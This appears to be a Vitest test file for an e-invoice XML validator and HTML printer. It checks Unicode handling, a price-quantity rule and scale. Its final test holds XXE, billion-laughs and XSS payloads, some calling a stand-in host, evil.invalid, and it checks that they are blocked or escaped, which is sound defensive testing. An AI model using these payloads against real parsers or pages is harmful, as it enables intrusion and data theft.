import { describe, expect, it } from 'vitest';
import {
  buildPrintableInvoiceHtml,
  parseXml,
  validateInvoiceXml,
} from '../../src/core';

describe('Q1 QA sweep: edge-case XML, XSS/XXE payloads, Unicode, and scale', () => {
  it('supports custom namespace prefixes, empty optional tags, and Unicode/currency symbols', () => {
    const xml = `<?xml version="1.0" encoding="UTF-8"?>
<inv:Invoice xmlns:inv="urn:oasis:names:specification:ubl:schema:xsd:Invoice-2"
             xmlns:agg="urn:oasis:names:specification:ubl:schema:xsd:CommonAggregateComponents-2"
             xmlns:bas="urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2">
  <bas:CustomizationID>urn:cen.eu:en16931:2017</bas:CustomizationID>
  <bas:ID>QA-UNI-2026-€1</bas:ID>
  <bas:IssueDate>2026-12-01</bas:IssueDate>
  <bas:InvoiceTypeCode>380</bas:InvoiceTypeCode>
  <bas:Note />
  <bas:DocumentCurrencyCode>GBP</bas:DocumentCurrencyCode>
  <agg:AccountingSupplierParty>
    <agg:Party>
      <agg:PartyLegalEntity>
        <bas:RegistrationName>Müller &amp; Söhne GmbH — Zürich £€¥</bas:RegistrationName>
      </agg:PartyLegalEntity>
      <agg:PostalAddress>
        <bas:CityName>München</bas:CityName>
        <agg:Country><bas:IdentificationCode>DE</bas:IdentificationCode></agg:Country>
      </agg:PostalAddress>
      <agg:PartyTaxScheme>
        <bas:CompanyID>DE111222333</bas:CompanyID>
        <agg:TaxScheme><bas:ID>VAT</bas:ID></agg:TaxScheme>
      </agg:PartyTaxScheme>
    </agg:Party>
  </agg:AccountingSupplierParty>
  <agg:AccountingCustomerParty>
    <agg:Party>
      <agg:PartyLegalEntity>
        <bas:RegistrationName>Société Générale Øresund A/S</bas:RegistrationName>
      </agg:PartyLegalEntity>
      <agg:PostalAddress>
        <agg:Country><bas:IdentificationCode>DK</bas:IdentificationCode></agg:Country>
      </agg:PostalAddress>
    </agg:Party>
  </agg:AccountingCustomerParty>
  <agg:TaxTotal>
    <bas:TaxAmount currencyID="GBP">0.00</bas:TaxAmount>
    <agg:TaxSubtotal>
      <bas:TaxableAmount currencyID="GBP">100.00</bas:TaxableAmount>
      <bas:TaxAmount currencyID="GBP">0.00</bas:TaxAmount>
      <agg:TaxCategory>
        <bas:ID>Z</bas:ID>
        <bas:Percent>0</bas:Percent>
        <agg:TaxScheme><bas:ID>VAT</bas:ID></agg:TaxScheme>
      </agg:TaxCategory>
    </agg:TaxSubtotal>
  </agg:TaxTotal>
  <agg:LegalMonetaryTotal>
    <bas:LineExtensionAmount currencyID="GBP">100.00</bas:LineExtensionAmount>
    <bas:TaxExclusiveAmount currencyID="GBP">100.00</bas:TaxExclusiveAmount>
    <bas:TaxInclusiveAmount currencyID="GBP">100.00</bas:TaxInclusiveAmount>
    <bas:PayableAmount currencyID="GBP">100.00</bas:PayableAmount>
  </agg:LegalMonetaryTotal>
  <agg:InvoiceLine>
    <bas:ID>1</bas:ID>
    <bas:InvoicedQuantity unitCode="EA">200</bas:InvoicedQuantity>
    <bas:LineExtensionAmount currencyID="GBP">100.00</bas:LineExtensionAmount>
    <agg:Item>
      <bas:Name>Precision Calibration (€/£) — Øresund</bas:Name>
      <agg:ClassifiedTaxCategory>
        <bas:ID>Z</bas:ID>
        <bas:Percent>0</bas:Percent>
        <agg:TaxScheme><bas:ID>VAT</bas:ID></agg:TaxScheme>
      </agg:ClassifiedTaxCategory>
    </agg:Item>
    <agg:Price>
      <bas:PriceAmount currencyID="GBP">50.00</bas:PriceAmount>
      <bas:BaseQuantity unitCode="EA">100</bas:BaseQuantity>
    </agg:Price>
  </agg:InvoiceLine>
</inv:Invoice>`;

    const report = validateInvoiceXml(xml);
    expect(report.ok).toBe(true);
    expect(report.invoice?.seller.name).toBe('Müller & Söhne GmbH — Zürich £€¥');
    expect(report.invoice?.buyer.name).toBe('Société Générale Øresund A/S');
    expect(report.invoice?.notes).toEqual([]);
    expect(report.invoice?.totals.payableAmount).toBe(100);
  });

  it('rejects zero/negative Price BaseQuantity with BR-PRICE-BASE', () => {
    const xml = `<?xml version="1.0" encoding="UTF-8"?>
<Invoice xmlns="urn:oasis:names:specification:ubl:schema:xsd:Invoice-2"
         xmlns:cac="urn:oasis:names:specification:ubl:schema:xsd:CommonAggregateComponents-2"
         xmlns:cbc="urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2">
  <cbc:CustomizationID>urn:cen.eu:en16931:2017</cbc:CustomizationID>
  <cbc:ID>BASE-0</cbc:ID>
  <cbc:IssueDate>2026-12-01</cbc:IssueDate>
  <cbc:InvoiceTypeCode>380</cbc:InvoiceTypeCode>
  <cbc:DocumentCurrencyCode>EUR</cbc:DocumentCurrencyCode>
  <cac:AccountingSupplierParty><cac:Party><cac:PartyName><cbc:Name>Seller</cbc:Name></cac:PartyName><cac:PostalAddress><cac:Country><cbc:IdentificationCode>DE</cbc:IdentificationCode></cac:Country></cac:PostalAddress></cac:Party></cac:AccountingSupplierParty>
  <cac:AccountingCustomerParty><cac:Party><cac:PartyName><cbc:Name>Buyer</cbc:Name></cac:PartyName><cac:PostalAddress><cac:Country><cbc:IdentificationCode>DE</cbc:IdentificationCode></cac:Country></cac:PostalAddress></cac:Party></cac:AccountingCustomerParty>
  <cac:TaxTotal><cbc:TaxAmount currencyID="EUR">0.00</cbc:TaxAmount><cac:TaxSubtotal><cbc:TaxableAmount currencyID="EUR">0.00</cbc:TaxableAmount><cbc:TaxAmount currencyID="EUR">0.00</cbc:TaxAmount><cac:TaxCategory><cbc:ID>Z</cbc:ID><cbc:Percent>0</cbc:Percent></cac:TaxCategory></cac:TaxSubtotal></cac:TaxTotal>
  <cac:LegalMonetaryTotal><cbc:LineExtensionAmount currencyID="EUR">0.00</cbc:LineExtensionAmount><cbc:TaxExclusiveAmount currencyID="EUR">0.00</cbc:TaxExclusiveAmount><cbc:TaxInclusiveAmount currencyID="EUR">0.00</cbc:TaxInclusiveAmount><cbc:PayableAmount currencyID="EUR">0.00</cbc:PayableAmount></cac:LegalMonetaryTotal>
  <cac:InvoiceLine>
    <cbc:ID>1</cbc:ID>
    <cbc:InvoicedQuantity unitCode="EA">1</cbc:InvoicedQuantity>
    <cbc:LineExtensionAmount currencyID="EUR">0.00</cbc:LineExtensionAmount>
    <cac:Item><cbc:Name>Item</cbc:Name><cac:ClassifiedTaxCategory><cbc:ID>Z</cbc:ID></cac:ClassifiedTaxCategory></cac:Item>
    <cac:Price><cbc:PriceAmount currencyID="EUR">0.00</cbc:PriceAmount><cbc:BaseQuantity>0</cbc:BaseQuantity></cac:Price>
  </cac:InvoiceLine>
</Invoice>`;
    const report = validateInvoiceXml(xml);
    expect(report.ok).toBe(false);
    expect(report.diagnostics.some((d) => d.id === 'BR-PRICE-BASE')).toBe(true);
  });

  it('handles invoices with 250 lines cleanly and accurately', () => {
    const lineCount = 250;
    const lines = Array.from({ length: lineCount }, (_, idx) => {
      const n = idx + 1;
      return `<cac:InvoiceLine>
        <cbc:ID>${n}</cbc:ID>
        <cbc:InvoicedQuantity unitCode="EA">2</cbc:InvoicedQuantity>
        <cbc:LineExtensionAmount currencyID="EUR">10.00</cbc:LineExtensionAmount>
        <cac:Item>
          <cbc:Name>Bulk Service Line #${n}</cbc:Name>
          <cac:ClassifiedTaxCategory><cbc:ID>S</cbc:ID><cbc:Percent>19</cbc:Percent></cac:ClassifiedTaxCategory>
        </cac:Item>
        <cac:Price><cbc:PriceAmount currencyID="EUR">5.00</cbc:PriceAmount></cac:Price>
      </cac:InvoiceLine>`;
    }).join('\n');

    const totalNet = (lineCount * 10).toFixed(2);
    const totalVat = (lineCount * 10 * 0.19).toFixed(2);
    const totalGross = (lineCount * 10 * 1.19).toFixed(2);

    const xml = `<?xml version="1.0" encoding="UTF-8"?>
<Invoice xmlns="urn:oasis:names:specification:ubl:schema:xsd:Invoice-2"
         xmlns:cac="urn:oasis:names:specification:ubl:schema:xsd:CommonAggregateComponents-2"
         xmlns:cbc="urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2">
  <cbc:CustomizationID>urn:cen.eu:en16931:2017</cbc:CustomizationID>
  <cbc:ID>BULK-250</cbc:ID>
  <cbc:IssueDate>2026-12-01</cbc:IssueDate>
  <cbc:InvoiceTypeCode>380</cbc:InvoiceTypeCode>
  <cbc:DocumentCurrencyCode>EUR</cbc:DocumentCurrencyCode>
  <cac:AccountingSupplierParty><cac:Party><cac:PartyLegalEntity><cbc:RegistrationName>Bulk Seller</cbc:RegistrationName></cac:PartyLegalEntity><cac:PostalAddress><cac:Country><cbc:IdentificationCode>DE</cbc:IdentificationCode></cac:Country></cac:PostalAddress><cac:PartyTaxScheme><cbc:CompanyID>DE999999999</cbc:CompanyID><cac:TaxScheme><cbc:ID>VAT</cbc:ID></cac:TaxScheme></cac:PartyTaxScheme></cac:Party></cac:AccountingSupplierParty>
  <cac:AccountingCustomerParty><cac:Party><cac:PartyLegalEntity><cbc:RegistrationName>Bulk Buyer</cbc:RegistrationName></cac:PartyLegalEntity><cac:PostalAddress><cac:Country><cbc:IdentificationCode>NL</cbc:IdentificationCode></cac:Country></cac:PostalAddress></cac:Party></cac:AccountingCustomerParty>
  <cac:TaxTotal><cbc:TaxAmount currencyID="EUR">${totalVat}</cbc:TaxAmount><cac:TaxSubtotal><cbc:TaxableAmount currencyID="EUR">${totalNet}</cbc:TaxableAmount><cbc:TaxAmount currencyID="EUR">${totalVat}</cbc:TaxAmount><cac:TaxCategory><cbc:ID>S</cbc:ID><cbc:Percent>19</cbc:Percent></cac:TaxCategory></cac:TaxSubtotal></cac:TaxTotal>
  <cac:LegalMonetaryTotal><cbc:LineExtensionAmount currencyID="EUR">${totalNet}</cbc:LineExtensionAmount><cbc:TaxExclusiveAmount currencyID="EUR">${totalNet}</cbc:TaxExclusiveAmount><cbc:TaxInclusiveAmount currencyID="EUR">${totalGross}</cbc:TaxInclusiveAmount><cbc:PayableAmount currencyID="EUR">${totalGross}</cbc:PayableAmount></cac:LegalMonetaryTotal>
  ${lines}
</Invoice>`;

    const report = validateInvoiceXml(xml);
    expect(report.ok).toBe(true);
    expect(report.invoice?.lines).toHaveLength(250);
    expect(report.invoice?.totals.payableAmount).toBe(2975);
  });

  it('blocks XXE, parameter entities, billion laughs, and escapes XSS across printable HTML', () => {
    const payloads = [
      '<!DOCTYPE invoice SYSTEM "http://evil.invalid/xxe.dtd"><Invoice/>',
      '<!doctype html><html><body>x</body></html>',
      '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]><Invoice>&lol2;</Invoice>',
      '<Invoice><ID>&custom_xxe;</ID></Invoice>',
    ];

    for (const payload of payloads) {
      const parsed = parseXml(payload);
      expect(parsed.ok).toBe(false);
      expect(['XML-003', 'XML-004']).toContain(parsed.diagnostics[0]?.id);
    }

    const xssInvoice = `<?xml version="1.0" encoding="UTF-8"?>
<Invoice xmlns="urn:oasis:names:specification:ubl:schema:xsd:Invoice-2"
         xmlns:cac="urn:oasis:names:specification:ubl:schema:xsd:CommonAggregateComponents-2"
         xmlns:cbc="urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2">
  <cbc:CustomizationID>urn:cen.eu:en16931:2017</cbc:CustomizationID>
  <cbc:ID>XSS&lt;/title&gt;&lt;img src=x onerror=alert(1)&gt;</cbc:ID>
  <cbc:IssueDate>2026-12-01</cbc:IssueDate>
  <cbc:InvoiceTypeCode>380</cbc:InvoiceTypeCode>
  <cbc:DocumentCurrencyCode>EUR</cbc:DocumentCurrencyCode>
  <cac:AccountingSupplierParty><cac:Party><cac:PartyName><cbc:Name><![CDATA[<script>fetch('https://evil.invalid')</script>]]></cbc:Name></cac:PartyName><cac:PostalAddress><cac:Country><cbc:IdentificationCode>DE</cbc:IdentificationCode></cac:Country></cac:PostalAddress></cac:Party></cac:AccountingSupplierParty>
  <cac:AccountingCustomerParty><cac:Party><cac:PartyName><cbc:Name>Buyer</cbc:Name></cac:PartyName><cac:PostalAddress><cac:Country><cbc:IdentificationCode>DE</cbc:IdentificationCode></cac:Country></cac:PostalAddress></cac:Party></cac:AccountingCustomerParty>
  <cac:TaxTotal><cbc:TaxAmount currencyID="EUR">0.00</cbc:TaxAmount><cac:TaxSubtotal><cbc:TaxableAmount currencyID="EUR">10.00</cbc:TaxableAmount><cbc:TaxAmount currencyID="EUR">0.00</cbc:TaxAmount><cac:TaxCategory><cbc:ID>Z</cbc:ID></cac:TaxCategory></cac:TaxSubtotal></cac:TaxTotal>
  <cac:LegalMonetaryTotal><cbc:LineExtensionAmount currencyID="EUR">10.00</cbc:LineExtensionAmount><cbc:TaxExclusiveAmount currencyID="EUR">10.00</cbc:TaxExclusiveAmount><cbc:TaxInclusiveAmount currencyID="EUR">10.00</cbc:TaxInclusiveAmount><cbc:PayableAmount currencyID="EUR">10.00</cbc:PayableAmount></cac:LegalMonetaryTotal>
  <cac:InvoiceLine><cbc:ID>1</cbc:ID><cbc:InvoicedQuantity unitCode="EA">1</cbc:InvoicedQuantity><cbc:LineExtensionAmount currencyID="EUR">10.00</cbc:LineExtensionAmount><cac:Item><cbc:Name><![CDATA[<iframe src="javascript:alert(1)">]]></cbc:Name><cac:ClassifiedTaxCategory><cbc:ID>Z</cbc:ID></cac:ClassifiedTaxCategory></cac:Item><cac:Price><cbc:PriceAmount currencyID="EUR">10.00</cbc:PriceAmount></cac:Price></cac:InvoiceLine>
</Invoice>`;

    const report = validateInvoiceXml(xssInvoice);
    const html = buildPrintableInvoiceHtml(report);
    expect(html).not.toContain('<script>');
    expect(html).not.toContain('<iframe ');
    expect(html).not.toContain('<img src=x');
    expect(html).toContain('&lt;script&gt;');
    expect(html).toContain('&lt;iframe src=&quot;javascript:alert(1)&quot;&gt;');
  });
});
